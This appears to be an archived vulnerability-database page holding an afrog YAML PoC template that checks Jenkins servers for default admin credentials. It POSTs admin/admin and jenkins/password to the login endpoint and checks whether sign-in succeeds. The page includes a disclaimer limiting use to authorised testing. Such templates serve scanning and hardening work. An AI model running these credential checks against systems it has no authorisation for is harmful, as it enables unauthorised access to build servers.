---
title: 'jenkins-default-pwd: Jenkins Default Password'
cve: ''
severity: 高危
type: ''
vendor: jenkins
product: Jenkins
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/jenkins-default-pwd.yaml
biupoc_url: https://poc.biu.life/ti/9UexzjQoJ8Y43ubmnwPxf0tspbuxr1VWHAj6zinCUJiiUCnfuA6RT_AU0C_ojdcra-bMh55WQgQ6V7F2
references:
- https://www.geeksforgeeks.org/devops/what-is-the-default-jenkins-password/
- https://stackoverflow.com/questions/25041125/default-jenkins-user-password
- https://www.jenkins.io/doc/book/system-administration/admin-password-reset-instructions/
- https://learn.microsoft.com/en-us/answers/questions/4294275/i-am-not-able-to-find-user-account-credentials-lik
- https://opensource.com/article/19/6/jenkins-admin-password-helm-kubernetes
- https://www.shellhacks.com/jenkins-default-password-username/
- https://github.com/jenkinsci/helm-charts/issues/550
- https://www.passwarden.com/help/use-cases/jenkins-default-password
- https://stackoverflow.com/questions/15227305/what-is-the-default-jenkins-password
- https://devops.stackexchange.com/questions/13677/i-cant-find-the-jenkins-password-to-unlock-the-website
---

# jenkins-default-pwd: Jenkins Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9UexzjQoJ8Y43ubmnwPxf0tspbuxr1VWHAj6zinCUJiiUCnfuA6RT_AU0C_ojdcra-bMh55WQgQ6V7F2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jenkins
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jenkins default admin login credentials were detected.

## PoC

```yaml
id: jenkins-default-pwd

info:
  name: Jenkins Default Password
  author: zan8in
  severity: high
  verified: true
  description: |-
    Jenkins default admin login credentials were detected.
  reference:
    - https://www.tenable.com/plugins/nessus/105243
  tags: default-login,jenkins
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /login
    expression: |
      response.status == 200 && response.body.bcontains(b'Sign in [Jenkins]')
    stop_if_mismatch: true
  r1:
    request:
      method: POST
      path: /j_spring_security_check
      body: |
        j_username=admin&j_password=admin&from=&Submit=Sign+in
    expression: |
      response.status == 302 && !response.headers["location"].contains("loginError")
    stop_if_match: true
  r2:
    request:
      method: POST
      path: /j_spring_security_check
      body: |
        j_username=jenkins&j_password=password&from=&Submit=Sign+in
    expression: |
      response.status == 302 && response.body.bcontains(b'<title>工作台 [Jenkins]</title>')
    stop_if_match: true
expression: r0() && (r1() || r2())
```

独立文件：[`pocs/2025/2025_jenkins-default-pwd-jenkins-default-password.yaml`](../../pocs/2025/2025_jenkins-default-pwd-jenkins-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/jenkins-default-pwd.yaml
- https://www.geeksforgeeks.org/devops/what-is-the-default-jenkins-password/
- https://stackoverflow.com/questions/25041125/default-jenkins-user-password
- https://www.jenkins.io/doc/book/system-administration/admin-password-reset-instructions/
- https://learn.microsoft.com/en-us/answers/questions/4294275/i-am-not-able-to-find-user-account-credentials-lik
- https://opensource.com/article/19/6/jenkins-admin-password-helm-kubernetes
- https://www.shellhacks.com/jenkins-default-password-username/
- https://github.com/jenkinsci/helm-charts/issues/550
- https://www.passwarden.com/help/use-cases/jenkins-default-password
- https://stackoverflow.com/questions/15227305/what-is-the-default-jenkins-password
- https://devops.stackexchange.com/questions/13677/i-cant-find-the-jenkins-password-to-unlock-the-website
